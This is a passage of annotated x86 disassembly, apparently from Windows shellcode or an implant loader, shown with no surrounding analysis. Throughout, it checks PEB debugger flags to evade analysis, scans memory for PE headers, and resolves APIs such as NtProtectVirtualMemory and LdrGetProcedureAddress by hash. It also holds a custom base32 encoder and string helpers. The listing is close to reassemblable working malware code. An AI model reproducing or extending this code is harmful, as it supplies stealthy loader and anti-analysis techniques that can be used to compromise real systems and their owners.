    mov dword ptr [esp + 4], 0
.L1e43:
    mov dword ptr [esp], 0xffffffff
/* wait logic: WaitForSingleObject((HANDLE)-1, 0) [stack args -1, 0, 0] (non-blocking wait variant) */
.L1e4a:
    call dword ptr [esp + 0x110]   /* wait call: WaitForSingleObject((HANDLE)-1, 0) [stack args -1, 0, 0] (non-blocking wait variant) */
.L1e51:
    sub esp, 0xc
.L1e54:
    mov dword ptr [esp], 0
.L1e5b:
    call dword ptr [esp + 0x11c]
.L1e62:
    sub esp, 4
.L1e65:
    add esp, 0x7c
.L1e68:
    pop ebx
.L1e69:
    pop esi
.L1e6a:
    pop edi
.L1e6b:
    pop ebp
.L1e6c:
    ret
.L1e6d:
    nop
.L1e6e:
    nop
.L1e6f:
    nop
.L1e70:
    push edi
.L1e71:
    xor eax, eax
.L1e73:
    mov ecx, 0x45
.L1e78:
    push esi
.L1e79:
    sub esp, 0x244
.L1e7f:
    lea esi, [esp + 0x12c]
.L1e86:
    mov edi, esi
.L1e88:
    rep stosd
.L1e8a:
    mov edx, dword ptr fs:[0x30]
.L1e91:
    movzx eax, byte ptr [edx + 0x68]
.L1e95:
    and eax, 0x70
.L1e98:
    cmp al, 0x70
.L1e9a:
    je .L2060
.L1ea0:
    mov eax, dword ptr [edx + 0xc]
.L1ea3:
    jmp short .L1eab
.L1ea5:
    .byte 0x8d,0x76,0x00   /* lea esi, [esi] */
.L1ea8:
    sub eax, 1
.L1eab:
    cmp word ptr [eax], 0x5a4d   /* literal "MZ" */
.L1eb0:
    jne short .L1ea8
.L1eb2:
    mov edx, dword ptr [eax + 0x3c]
.L1eb5:
    lea ecx, [edx - 0x40]
.L1eb8:
    cmp ecx, 0x3bf
.L1ebe:
    ja short .L1ea8
.L1ec0:
    cmp dword ptr [eax + edx], 0x4550
.L1ec7:
    jne short .L1ea8
.L1ec9:
    mov dword ptr [esp], esi
.L1ecc:
    mov dword ptr [esp + 8], eax
.L1ed0:
    mov dword ptr [esp + 4], 0x7cd38ecb   /* API hash 0x7cd38ecb -> RtlFreeHeap */
.L1ed8:
    mov dword ptr [esp + 0x1a0], eax
.L1edf:
    call .L410
.L1ee4:
    mov dword ptr [esp], esi
.L1ee7:
    mov dword ptr [esp + 0x1c4], eax
.L1eee:
    mov eax, dword ptr [esp + 0x1a0]
.L1ef5:
    mov dword ptr [esp + 4], 0x5a6ec33a   /* API hash 0x5a6ec33a -> sprintf */
.L1efd:
    mov dword ptr [esp + 8], eax
.L1f01:
    call .L410
.L1f06:
    mov dword ptr [esp], esi
.L1f09:
    mov dword ptr [esp + 0x1b4], eax
.L1f10:
    mov eax, dword ptr [esp + 0x1a0]
.L1f17:
    mov dword ptr [esp + 4], 0xce1f3910   /* API hash 0xce1f3910 -> NtProtectVirtualMemory */
.L1f1f:
    mov dword ptr [esp + 8], eax
.L1f23:
    call .L410
.L1f28:
    mov dword ptr [esp + 8], 1
.L1f30:
    mov dword ptr [esp + 4], 0
.L1f38:
    mov dword ptr [esp], eax
.L1f3b:
    mov dword ptr [esp + 0x1cc], eax
.L1f42:
    call .L830
.L1f47:
    mov word ptr [esp + 0x1e6], ax
.L1f4f:
    mov eax, dword ptr [esp + 0x1cc]
.L1f56:
    mov dword ptr [esp], eax
.L1f59:
    call .L650
.L1f5e:
    mov dword ptr [esp], esi
.L1f61:
    mov dword ptr [esp + 0x1f4], eax
.L1f68:
    mov eax, dword ptr [esp + 0x1a0]
.L1f6f:
    mov dword ptr [esp + 4], 0x451b6c4c   /* API hash 0x451b6c4c -> LdrGetDllHandleEx */
.L1f77:
    mov dword ptr [esp + 8], eax
.L1f7b:
    call .L410
.L1f80:
    mov dword ptr [esp], esi
.L1f83:
    mov dword ptr [esp + 0x1d4], eax
.L1f8a:
    mov eax, dword ptr [esp + 0x1a0]
.L1f91:
    mov dword ptr [esp + 4], 0x12e6f825   /* API hash 0x12e6f825 -> LdrGetProcedureAddress */
.L1f99:
    mov dword ptr [esp + 8], eax
.L1f9d:
    call .L410
.L1fa2:
    mov dword ptr [esp + 8], 1
.L1faa:
    mov dword ptr [esp + 4], 0xfe6e3d5a   /* module-name hash 0xfe6e3d5a -> kernel32.dll */
.L1fb2:
    mov dword ptr [esp], 0
.L1fb9:
    mov dword ptr [esp + 0x1d0], eax
.L1fc0:
    mov dword ptr [esp + 0x124], 0
.L1fcb:
    mov dword ptr [esp + 0x128], 0
.L1fd6:
    call .L530
.L1fdb:
    mov dword ptr [esp], eax
.L1fde:
    mov dword ptr [esp + 0x128], eax
.L1fe5:
    call .L25e0
.L1fea:
    mov dword ptr [esp + 8], 0
.L1ff2:
    add eax, eax
.L1ff4:
    mov dword ptr [esp + 4], 0
.L1ffc:
    mov word ptr [esp + 0x124], ax
.L2004:
    add eax, 2
.L2007:
    mov word ptr [esp + 0x126], ax
.L200f:
    lea eax, [esp + 0x1a4]
.L2016:
    mov dword ptr [esp + 0x10], eax
.L201a:
    lea eax, [esp + 0x124]
.L2021:
    mov dword ptr [esp + 0xc], eax
.L2025:
    mov dword ptr [esp], 1
.L202c:
    call dword ptr [esp + 0x1d4]
.L2033:
    mov ecx, 0x45
.L2038:
    sub esp, 0x14
.L203b:
    mov eax, dword ptr [esp + 0x254]
.L2042:
    mov edi, esp
.L2044:
    mov dword ptr [esp + 0x118], eax
.L204b:
    mov eax, dword ptr [esp + 0x250]
.L2052:
    mov dword ptr [esp + 0x114], eax
.L2059:
    rep movsd
.L205b:
    call .L1200
.L2060:
    add esp, 0x244
.L2066:
    pop esi
.L2067:
    pop edi
.L2068:
    ret
.L2069:
    nop
.L206a:
    nop
.L206b:
    nop
.L206c:
    nop
.L206d:
    nop
.L206e:
    nop
.L206f:
    nop
.L2070:
    mov edx, dword ptr [esp + 4]
.L2074:
    test edx, edx
.L2076:
    je short .L20a0
.L2078:
    movsx eax, byte ptr [edx]
.L207b:
    xor ecx, ecx
.L207d:
    sub eax, 0x30
.L2080:
    cmp eax, 9
.L2083:
    ja short .L209c
.L2085:
    .byte 0x8d,0x76,0x00   /* lea esi, [esi] */
.L2088:
    lea ecx, [ecx + ecx*4]
.L208b:
    add edx, 1
.L208e:
    lea ecx, [eax + ecx*2]
.L2091:
    movsx eax, byte ptr [edx]
.L2094:
    sub eax, 0x30
.L2097:
    cmp eax, 9
.L209a:
    jbe short .L2088
.L209c:
    mov eax, ecx
.L209e:
    ret
.L209f:
    nop
.L20a0:
    xor ecx, ecx
.L20a2:
    mov eax, ecx
.L20a4:
    ret
.L20a5:
    nop
.L20a6:
    nop
.L20a7:
    nop
.L20a8:
    nop
.L20a9:
    nop
.L20aa:
    nop
.L20ab:
    nop
.L20ac:
    nop
.L20ad:
    nop
.L20ae:
    nop
.L20af:
    nop
.L20b0:
    push ebp
.L20b1:
    push edi
.L20b2:
    push esi
.L20b3:
    push ebx
.L20b4:
    sub esp, 0x3c
.L20b7:
    mov ebx, dword ptr [esp + 0x50]
.L20bb:
    mov esi, dword ptr [esp + 0x54]
.L20bf:
    lea ebp, [esp + 0x2c]
.L20c3:
    mov dword ptr [esp + 0x18], 0
.L20cb:
    mov edi, dword ptr [esp + 0x58]
.L20cf:
    mov dword ptr [esp + 0x14], 0
.L20d7:
    mov dword ptr [esp + 0x10], ebp
.L20db:
    mov dword ptr [esp + 0xc], 0
.L20e3:
    mov dword ptr [esp + 8], 1
.L20eb:
    mov dword ptr [esp + 4], 0
.L20f3:
    mov dword ptr [esp], esi
.L20f6:
    call dword ptr [ebx + 0x10c]
.L20fc:
    sub esp, 0x1c
.L20ff:
    mov eax, dword ptr [esp + 0x2c]
.L2103:
    mov edx, dword ptr fs:[0x18]
.L210a:
    add eax, 1
.L210d:
    mov dword ptr [esp + 4], 8
.L2115:
    mov dword ptr [esp + 8], eax
.L2119:
    mov eax, dword ptr [edx + 0x30]
.L211c:
    mov eax, dword ptr [eax + 0x18]
.L211f:
    mov dword ptr [esp], eax
.L2122:
    call dword ptr [ebx + 0x90]
.L2128:
    mov dword ptr [edi], eax
.L212a:
    sub esp, 0xc
.L212d:
    test eax, eax
.L212f:
    je short .L21b0
.L2131:
    mov dword ptr [esp], esi
.L2134:
    mov dword ptr [esp + 0x18], 0
.L213c:
    mov dword ptr [esp + 0x14], 0
.L2144:
    mov dword ptr [esp + 0x10], ebp
.L2148:
    mov dword ptr [esp + 0xc], eax
.L214c:
    mov dword ptr [esp + 8], 1
.L2154:
    mov dword ptr [esp + 4], 0
.L215c:
    call dword ptr [ebx + 0x10c]
.L2162:
    sub esp, 0x1c
.L2165:
    mov esi, eax
.L2167:
    test eax, eax
.L2169:
    jne short .L21a0
.L216b:
    mov edx, dword ptr [edi]
.L216d:
    mov eax, dword ptr fs:[0x18]
.L2173:
    mov dword ptr [esp + 8], edx
.L2177:
    mov dword ptr [esp + 4], 0
.L217f:
    mov eax, dword ptr [eax + 0x30]
.L2182:
    mov eax, dword ptr [eax + 0x18]
.L2185:
    mov dword ptr [esp], eax
.L2188:
    call dword ptr [ebx + 0x98]
.L218e:
    mov eax, esi
.L2190:
    sub esp, 0xc
.L2193:
    add esp, 0x3c
.L2196:
    pop ebx
.L2197:
    pop esi
.L2198:
    pop edi
.L2199:
    pop ebp
.L219a:
    ret
.L219b:
    .byte 0x8d,0x74,0x26,0x00   /* lea esi, [esi] */
.L219f:
    nop
.L21a0:
    mov esi, dword ptr [esp + 0x2c]
.L21a4:
    add esp, 0x3c
.L21a7:
    pop ebx
.L21a8:
    mov eax, esi
.L21aa:
    pop esi
.L21ab:
    pop edi
.L21ac:
    pop ebp
.L21ad:
    ret
.L21ae:
    .byte 0x66,0x90   /* nop */
.L21b0:
    add esp, 0x3c
.L21b3:
    mov esi, 0x7a
.L21b8:
    pop ebx
.L21b9:
    mov eax, esi
.L21bb:
    pop esi
.L21bc:
    pop edi
.L21bd:
    pop ebp
.L21be:
    ret
.L21bf:
    nop
.L21c0:
    push ebp
.L21c1:
    push edi
.L21c2:
    push esi
.L21c3:
    push ebx
.L21c4:
    sub esp, 0x5c
.L21c7:
    mov edx, dword ptr [esp + 0x78]
.L21cb:
    mov dword ptr [esp + 0x2f], 0x44434241   /* literal "ABCD" */
.L21d3:
    mov dword ptr [esp + 0x33], 0x48474645   /* literal "EFGH" */
.L21db:
    add edx, edx
.L21dd:
    mov dword ptr [esp + 0x37], 0x4c4b4a49   /* literal "IJKL" */
.L21e5:
    mov dword ptr [esp + 0x3b], 0x504f4e4d   /* literal "MNOP" */
.L21ed:
    mov dword ptr [esp + 0x3f], 0x54535251   /* literal "QRST" */
.L21f5:
    mov dword ptr [esp + 0x43], 0x58575655   /* literal "UVWX" */
.L21fd:
    mov dword ptr [esp + 0x47], 0x33325a59   /* literal "YZ23" */
.L2205:
    mov dword ptr [esp + 0x4b], 0x37363534   /* literal "4567" */
.L220d:
    mov byte ptr [esp + 0x4f], 0
.L2212:
    mov eax, dword ptr fs:[0x18]
.L2218:
    mov dword ptr [esp + 8], edx
.L221c:
    mov dword ptr [esp + 4], 8
.L2224:
    mov eax, dword ptr [eax + 0x30]
.L2227:
    mov eax, dword ptr [eax + 0x18]
.L222a:
    mov dword ptr [esp], eax
.L222d:
    mov eax, dword ptr [esp + 0x70]
.L2231:
    call dword ptr [eax + 0x90]
.L2237:
    sub esp, 0xc
.L223a:
    mov ebp, eax
.L223c:
    mov eax, dword ptr [esp + 0x7c]
.L2240:
    mov dword ptr [eax], ebp
.L2242:
    mov eax, dword ptr [esp + 0x78]
.L2246:
    test eax, eax
.L2248:
    je .L233d
.L224e:
    mov dword ptr [esp + 0x10], 0
.L2256:
    mov dword ptr [esp + 0x14], 0
.L225e:
    .byte 0x66,0x90   /* nop */
.L2260:
    mov eax, dword ptr [esp + 0x78]
.L2264:
    sub eax, dword ptr [esp + 0x10]
.L2268:
    mov edi, 5
.L226d:
    cmp eax, 5
.L2270:
    cmovbe edi, eax
.L2273:
    xor edx, edx
.L2275:
    lea eax, [edi - 1]
.L2278:
    mov dword ptr [esp + 0x18], edi
.L227c:
    mov dword ptr [esp + 0x1c], eax
.L2280:
    jmp short .L22b0
.L2282:
    .byte 0x8d,0xb6,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L2288:
    mov ecx, ebx
.L228a:
    sar eax, cl
.L228c:
    mov ecx, eax
.L228e:
    mov eax, ecx
.L2290:
    mov edi, dword ptr [esp + 0x14]
.L2294:
    add ebp, edx
.L2296:
    add edx, 1
.L2299:
    and eax, 0x1f
.L229c:
    movzx eax, byte ptr [esp + eax + 0x2f]
.L22a1:
    mov byte ptr [ebp + edi], al
.L22a5:
    cmp edx, 8
.L22a8:
    je short .L231e
.L22aa:
    mov eax, dword ptr [esp + 0x7c]
.L22ae:
    mov ebp, dword ptr [eax]
.L22b0:
    lea ecx, [edx + edx*4]
.L22b3:
    mov ebx, 3
.L22b8:
    mov esi, ecx
.L22ba:
    and ecx, 7
.L22bd:
    sar esi, 3
.L22c0:
    sub ebx, ecx
.L22c2:
    cmp dword ptr [esp + 0x18], esi
.L22c6:
    jle short .L2300
.L22c8:
    mov eax, dword ptr [esp + 0x10]
.L22cc:
    lea edi, [esi + eax]
.L22cf:
    mov eax, dword ptr [esp + 0x74]
.L22d3:
    movzx eax, byte ptr [eax + edi]
.L22d7:
    test ebx, ebx
.L22d9:
    jg short .L2288
.L22db:
    sub ecx, 3
.L22de:
    shl eax, cl
.L22e0:
    mov ecx, eax
.L22e2:
    test ebx, ebx
.L22e4:
    je short .L228e
.L22e6:
    cmp dword ptr [esp + 0x1c], esi
.L22ea:
    jle short .L228e
.L22ec:
    mov esi, dword ptr [esp + 0x74]
.L22f0:
    lea ecx, [ebx + 8]
.L22f3:
    movzx esi, byte ptr [esi + edi + 1]
.L22f8:
    sar esi, cl
.L22fa:
    mov ecx, esi
.L22fc:
    or ecx, eax
.L22fe:
    jmp short .L228e
.L2300:
    mov edi, dword ptr [esp + 0x14]
.L2304:
    mov ecx, dword ptr [esp + 0x7c]
.L2308:
    lea eax, [edi + edx]
.L230b:
    lea edx, [edi + 8]
.L230e:
    jmp short .L2312
.L2310:
    mov ebp, dword ptr [ecx]
.L2312:
    mov byte ptr [ebp + eax], 0x3d
.L2317:
    add eax, 1
.L231a:
    cmp edx, eax
.L231c:
    jne short .L2310
.L231e:
    add dword ptr [esp + 0x10], 5
.L2323:
    mov eax, dword ptr [esp + 0x10]
.L2327:
    add dword ptr [esp + 0x14], 8
.L232c:
    cmp dword ptr [esp + 0x78], eax
.L2330:
    jbe short .L2345
.L2332:
    mov eax, dword ptr [esp + 0x7c]
.L2336:
    mov ebp, dword ptr [eax]
.L2338:
    jmp .L2260
.L233d:
    mov dword ptr [esp + 0x14], 0
.L2345:
    mov eax, dword ptr [esp + 0x14]
.L2349:
    add esp, 0x5c
.L234c:
    pop ebx
.L234d:
    pop esi
.L234e:
    pop edi
.L234f:
    pop ebp
.L2350:
    ret
.L2351:
    nop
.L2352:
    nop
.L2353:
    nop
.L2354:
    nop
.L2355:
    nop
.L2356:
    nop
.L2357:
    nop
.L2358:
    nop
.L2359:
    nop
.L235a:
    nop
.L235b:
    nop
.L235c:
    nop
.L235d:
    nop
.L235e:
    nop
.L235f:
    nop
.L2360:
    push ebp
.L2361:
    push edi
.L2362:
    push esi
.L2363:
    push ebx
.L2364:
    sub esp, 0x3c
.L2367:
    mov ebx, dword ptr [esp + 0x50]
.L236b:
    mov esi, dword ptr [esp + 0x54]
.L236f:
    lea ebp, [esp + 0x2c]
.L2373:
    mov dword ptr [esp + 0xc], 0
.L237b:
    mov edi, dword ptr [esp + 0x58]
.L237f:
    mov dword ptr [esp + 0x10], ebp
.L2383:
    mov dword ptr [esp + 8], 0x40000001
.L238b:
    mov dword ptr [esp + 4], edi
.L238f:
    mov dword ptr [esp], esi
.L2392:
    call dword ptr [ebx + 0x110]
.L2398:
    sub esp, 0x14
.L239b:
    mov eax, dword ptr [esp + 0x2c]
.L239f:
    mov ecx, dword ptr fs:[0x18]
.L23a6:
    add eax, 1
.L23a9:
    mov dword ptr [esp + 4], 8
.L23b1:
    mov dword ptr [esp + 8], eax
.L23b5:
    mov eax, dword ptr [ecx + 0x30]
.L23b8:
    mov eax, dword ptr [eax + 0x18]
.L23bb:
    mov dword ptr [esp], eax
.L23be:
    call dword ptr [ebx + 0x90]
.L23c4:
    sub esp, 0xc
.L23c7:
    mov edx, dword ptr [esp + 0x5c]
.L23cb:
    mov dword ptr [edx], eax
.L23cd:
    test eax, eax
.L23cf:
    je short .L2440
.L23d1:
    mov dword ptr [esp], esi
.L23d4:
    mov dword ptr [esp + 0x10], ebp
.L23d8:
    mov dword ptr [esp + 0xc], eax
.L23dc:
    mov dword ptr [esp + 8], 0x40000001
.L23e4:
    mov dword ptr [esp + 4], edi
.L23e8:
    call dword ptr [ebx + 0x110]
.L23ee:
    sub esp, 0x14
.L23f1:
    mov esi, eax
.L23f3:
    test eax, eax
.L23f5:
    jne short .L2430
.L23f7:
    mov ecx, dword ptr [esp + 0x5c]
.L23fb:
    mov eax, dword ptr fs:[0x18]
.L2401:
    mov edx, dword ptr [ecx]
.L2403:
    mov dword ptr [esp + 4], 0
.L240b:
    mov dword ptr [esp + 8], edx
.L240f:
    mov eax, dword ptr [eax + 0x30]
.L2412:
    mov eax, dword ptr [eax + 0x18]
.L2415:
    mov dword ptr [esp], eax
.L2418:
    call dword ptr [ebx + 0x98]
.L241e:
    mov eax, esi
.L2420:
    sub esp, 0xc
.L2423:
    add esp, 0x3c
.L2426:
    pop ebx
.L2427:
    pop esi
.L2428:
    pop edi
.L2429:
    pop ebp
.L242a:
    ret
.L242b:
    .byte 0x8d,0x74,0x26,0x00   /* lea esi, [esi] */
.L242f:
    nop
.L2430:
    add esp, 0x3c
.L2433:
    mov esi, 1
.L2438:
    pop ebx
.L2439:
    mov eax, esi
.L243b:
    pop esi
.L243c:
    pop edi
.L243d:
    pop ebp
.L243e:
    ret
.L243f:
    nop
.L2440:
    add esp, 0x3c
.L2443:
    mov esi, 0x7a
.L2448:
    pop ebx
.L2449:
    mov eax, esi
.L244b:
    pop esi
.L244c:
    pop edi
.L244d:
    pop ebp
.L244e:
    ret
.L244f:
    nop
.L2450:
    push edi
.L2451:
    push esi
.L2452:
    mov eax, dword ptr [esp + 0xc]
.L2456:
    mov esi, dword ptr [esp + 0x10]
.L245a:
    mov ecx, dword ptr [esp + 0x14]
.L245e:
    test eax, eax
.L2460:
    je short .L2480
.L2462:
    test esi, esi
.L2464:
    je short .L2480
.L2466:
    lea edx, [eax + ecx]
.L2469:
    mov edi, eax
.L246b:
    test ecx, ecx
.L246d:
    je short .L2475
.L246f:
    nop
.L2470:
    movsb
.L2471:
    cmp edi, edx
.L2473:
    jne short .L2470
.L2475:
    pop esi
.L2476:
    pop edi
.L2477:
    ret
.L2478:
    .byte 0x8d,0xb4,0x26,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L247f:
    nop
.L2480:
    xor eax, eax
.L2482:
    pop esi
.L2483:
    pop edi
.L2484:
    ret
.L2485:
    nop
.L2486:
    nop
.L2487:
    nop
.L2488:
    nop
.L2489:
    nop
.L248a:
    nop
.L248b:
    nop
.L248c:
    nop
.L248d:
    nop
.L248e:
    nop
.L248f:
    nop
.L2490:
    push edi
.L2491:
    push esi
.L2492:
    push ebx
.L2493:
    mov ecx, dword ptr [esp + 0x10]
.L2497:
    mov esi, dword ptr [esp + 0x14]
.L249b:
    test ecx, ecx
.L249d:
    je short .L24d2
.L249f:
    test esi, esi
.L24a1:
    je short .L24d2
.L24a3:
    mov eax, esi
.L24a5:
    call .L2550
.L24aa:
    mov ebx, eax
.L24ac:
    mov eax, ecx
.L24ae:
    call .L2550
.L24b3:
    lea edi, [ecx + eax]
.L24b6:
    test ebx, ebx
.L24b8:
    je short .L24cf
.L24ba:
    lea eax, [esi + ebx]
.L24bd:
    .byte 0x8d,0x76,0x00   /* lea esi, [esi] */
.L24c0:
    movsb
.L24c1:
    cmp esi, eax
.L24c3:
    jne short .L24c0
.L24c5:
    mov eax, ecx
.L24c7:
    call .L2550
.L24cc:
    lea edi, [ecx + eax]
.L24cf:
    mov byte ptr [edi], 0
.L24d2:
    pop ebx
.L24d3:
    pop esi
.L24d4:
    pop edi
.L24d5:
    ret
.L24d6:
    nop
.L24d7:
    nop
.L24d8:
    nop
.L24d9:
    nop
.L24da:
    nop
.L24db:
    nop
.L24dc:
    nop
.L24dd:
    nop
.L24de:
    nop
.L24df:
    nop
.L24e0:
    push esi
.L24e1:
    push ebx
.L24e2:
    mov ebx, dword ptr [esp + 0xc]
.L24e6:
    mov esi, dword ptr [esp + 0x10]
.L24ea:
    test ebx, ebx
.L24ec:
    je short .L2528
.L24ee:
    test esi, esi
.L24f0:
    je short .L2528
.L24f2:
    xor eax, eax
.L24f4:
    jmp short .L2507
.L24f6:
    .byte 0x8d,0xb4,0x26,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L24fd:
    .byte 0x8d,0x76,0x00   /* lea esi, [esi] */
.L2500:
    add eax, 1
.L2503:
    cmp dl, cl
.L2505:
    jne short .L2520
.L2507:
    movzx edx, byte ptr [ebx + eax]
.L250b:
    movzx ecx, byte ptr [esi + eax]
.L250f:
    test dl, dl
.L2511:
    jne short .L2500
.L2513:
    movzx eax, cl
.L2516:
    neg eax
.L2518:
    pop ebx
.L2519:
    pop esi
.L251a:
    ret
.L251b:
    .byte 0x8d,0x74,0x26,0x00   /* lea esi, [esi] */
.L251f:
    nop
.L2520:
    movzx eax, dl
.L2523:
    pop ebx
.L2524:
    pop esi
.L2525:
    sub eax, ecx
.L2527:
    ret
.L2528:
    mov eax, 0xffffffff
.L252d:
    jmp short .L2518
.L252f:
    nop
.L2530:
    mov eax, dword ptr [esp + 4]
.L2534:
    test eax, eax
.L2536:
    je short .L2540
.L2538:
    .byte 0xe9,0x13,0x00,0x00,0x00   /* jmp 0x2550 */
.L253d:
    .byte 0x8d,0x76,0x00   /* lea esi, [esi] */
.L2540:
    xor eax, eax
.L2542:
    ret
.L2543:
    nop
.L2544:
    nop
.L2545:
    nop
.L2546:
    nop
.L2547:
    nop
.L2548:
    nop
.L2549:
    nop
.L254a:
    nop
.L254b:
    nop
.L254c:
    nop
.L254d:
    nop
.L254e:
    nop
.L254f:
    nop
.L2550:
    mov edx, eax
.L2552:
    xor eax, eax
.L2554:
    cmp byte ptr [edx], 0
.L2557:
    je short .L2570
.L2559:
    .byte 0x8d,0xb4,0x26,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L2560:
    add eax, 1
.L2563:
    cmp byte ptr [edx + eax], 0
.L2567:
    jne short .L2560
.L2569:
    ret
.L256a:
    .byte 0x8d,0xb6,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L2570:
    ret
.L2571:
    nop
.L2572:
    nop
.L2573:
    nop
.L2574:
    nop
.L2575:
    nop
.L2576:
    nop
.L2577:
    nop
.L2578:
    nop
.L2579:
    nop
.L257a:
    nop
.L257b:
    nop
.L257c:
    nop
.L257d:
    nop
.L257e:
    nop
.L257f:
    nop
.L2580:
    push esi
.L2581:
    push ebx
.L2582:
    mov ecx, dword ptr [esp + 0xc]
.L2586:
    mov ebx, dword ptr [esp + 0x10]
.L258a:
    test ecx, ecx
.L258c:
    je short .L25d0
.L258e:
    test ebx, ebx
.L2590:
    je short .L25d0
.L2592:
    movzx esi, byte ptr [ebx]
.L2595:
    mov eax, ecx
.L2597:
    mov edx, esi
.L2599:
    test dl, dl
.L259b:
    jne short .L25a3
.L259d:
    jmp short .L25ca
.L259f:
    nop
.L25a0:
    add ecx, 1
.L25a3:
    movzx eax, byte ptr [ecx]
.L25a6:
    test al, al
.L25a8:
    je short .L25d0
.L25aa:
    mov edx, esi
.L25ac:
    cmp dl, al
.L25ae:
    jne short .L25a0
.L25b0:
    xor eax, eax
.L25b2:
    .byte 0x8d,0xb6,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L25b8:
    cmp byte ptr [ecx + eax], dl
.L25bb:
    jne short .L25a0
.L25bd:
    add eax, 1
.L25c0:
    movzx edx, byte ptr [ebx + eax]
.L25c4:
    test dl, dl
.L25c6:
    jne short .L25b8
.L25c8:
    mov eax, ecx
.L25ca:
    pop ebx
.L25cb:
    pop esi
.L25cc:
    ret
.L25cd:
    .byte 0x8d,0x76,0x00   /* lea esi, [esi] */
.L25d0:
    xor eax, eax
.L25d2:
    pop ebx
.L25d3:
    pop esi
.L25d4:
    ret
.L25d5:
    nop
.L25d6:
    nop
.L25d7:
    nop
.L25d8:
    nop
.L25d9:
    nop
.L25da:
    nop
.L25db:
    nop
.L25dc:
    nop
.L25dd:
    nop
.L25de:
    nop
.L25df:
    nop
.L25e0:
    mov eax, dword ptr [esp + 4]
.L25e4:
    test eax, eax
.L25e6:
    je short .L25f0
.L25e8:
    .byte 0xe9,0x13,0x00,0x00,0x00   /* jmp 0x2600 */
.L25ed:
    .byte 0x8d,0x76,0x00   /* lea esi, [esi] */
.L25f0:
    xor eax, eax
.L25f2:
    ret
.L25f3:
    nop
.L25f4:
    nop
.L25f5:
    nop
.L25f6:
    nop
.L25f7:
    nop
.L25f8:
    nop
.L25f9:
    nop
.L25fa:
    nop
.L25fb:
    nop
.L25fc:
    nop
.L25fd:
    nop
.L25fe:
    nop
.L25ff:
    nop
.L2600:
    cmp word ptr [eax], 0
.L2604:
    je short .L2645
.L2606:
    xor edx, edx
.L2608:
    jmp short .L2630
.L260a:
    .byte 0x8d,0xb6,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L2610:
    cmp word ptr [eax + edx*2 + 4], 0
.L2616:
    lea ecx, [edx + 2]
.L2619:
    je short .L263b
.L261b:
    cmp word ptr [eax + edx*2 + 6], 0
.L2621:
    lea ecx, [edx + 3]
.L2624:
    je short .L263b
.L2626:
    add edx, 4
.L2629:
    cmp word ptr [eax + edx*2], 0
.L262e:
    je short .L2640
.L2630:
    cmp word ptr [eax + edx*2 + 2], 0
.L2636:
    lea ecx, [edx + 1]
.L2639:
    jne short .L2610
.L263b:
    mov eax, ecx
.L263d:
    ret
.L263e:
    .byte 0x66,0x90   /* nop */
.L2640:
    mov ecx, edx
.L2642:
    mov eax, ecx
.L2644:
    ret
.L2645:
    xor ecx, ecx
.L2647:
    jmp short .L263b
.L2649:
    nop
.L264a:
    nop
.L264b:
    nop
.L264c:
    nop
.L264d:
    nop
.L264e:
    nop
.L264f:
    nop
.L2650:
    movsx eax, byte ptr [esp + 8]
.L2655:
    add eax, dword ptr [esp + 4]
.L2659:
    mov edx, eax
.L265b:
    shr eax, 8
.L265e:
    add eax, edx
.L2660:
    mov edx, eax
.L2662:
    shl edx, 7
.L2665:
    xor eax, edx
.L2667:
    ret
.L2668:
    nop
.L2669:
    nop
.L266a:
    nop
.L266b:
    nop
.L266c:
    nop
.L266d:
    nop
.L266e:
    nop
.L266f:
    nop
.L2670:
    movzx eax, byte ptr [esp + 8]
.L2675:
    add eax, dword ptr [esp + 4]
.L2679:
    mov edx, eax
.L267b:
    shr eax, 8
.L267e:
    add eax, edx
.L2680:
    mov edx, eax
.L2682:
    shl edx, 7
.L2685:
    xor eax, edx
.L2687:
    ret
.L2688:
    nop
.L2689:
    nop
.L268a:
    nop
.L268b:
    nop
.L268c:
    nop
.L268d:
    nop
.L268e:
    nop
.L268f:
    nop
.L2690:
    push ebx
.L2691:
    sub esp, 0x28
.L2694:
    mov ebx, dword ptr [esp + 0x30]
.L2698:
    call .L690
.L269d:
    test eax, eax
.L269f:
    jne short .L26ad
.L26a1:
    movzx eax, word ptr [ebx + 0xb8]
.L26a8:
    test ax, ax
.L26ab:
    jne short .L26f0
.L26ad:
    mov eax, dword ptr [esp + 0x48]
.L26b1:
    mov dword ptr [esp + 0x14], eax
.L26b5:
    mov eax, dword ptr [esp + 0x44]
.L26b9:
    mov dword ptr [esp + 0x10], eax
.L26bd:
    mov eax, dword ptr [esp + 0x40]
.L26c1:
    mov dword ptr [esp + 0xc], eax
.L26c5:
    mov eax, dword ptr [esp + 0x3c]
.L26c9:
    mov dword ptr [esp + 8], eax
.L26cd:
    mov eax, dword ptr [esp + 0x38]
.L26d1:
    mov dword ptr [esp + 4], eax
.L26d5:
    mov eax, dword ptr [esp + 0x34]
.L26d9:
    mov dword ptr [esp], eax
.L26dc:
    call dword ptr [ebx + 0x9c]
.L26e2:
    sub esp, 0x18
.L26e5:
    add esp, 0x28
.L26e8:
    pop ebx
.L26e9:
    ret
.L26ea:
    .byte 0x8d,0xb6,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L26f0:
    mov edx, dword ptr [ebx + 0xc4]
.L26f6:
    mov dword ptr [esp + 0x18], eax
.L26fa:
    mov eax, dword ptr [esp + 0x48]
.L26fe:
    mov dword ptr [esp + 0x1c], edx
.L2702:
    mov dword ptr [esp + 0x14], eax
.L2706:
    mov eax, dword ptr [esp + 0x44]
.L270a:
    mov dword ptr [esp + 0x10], eax
.L270e:
    mov eax, dword ptr [esp + 0x40]
.L2712:
    mov dword ptr [esp + 0xc], eax
.L2716:
    mov eax, dword ptr [esp + 0x3c]
.L271a:
    mov dword ptr [esp + 8], eax
.L271e:
    mov eax, dword ptr [esp + 0x38]
.L2722:
    mov dword ptr [esp + 4], eax
.L2726:
    mov eax, dword ptr [esp + 0x34]
.L272a:
    mov dword ptr [esp], eax
.L272d:
    call .L7
.L2732:
    add esp, 0x28
.L2735:
    pop ebx
.L2736:
    ret
.L2737:
    nop
.L2738:
    nop
.L2739:
    nop
.L273a:
    nop
.L273b:
    nop
.L273c:
    nop
.L273d:
    nop
.L273e:
    nop
.L273f:
    nop
.L2740:
    push ebx
.L2741:
    sub esp, 0x28
.L2744:
    mov ebx, dword ptr [esp + 0x30]
.L2748:
    call .L690
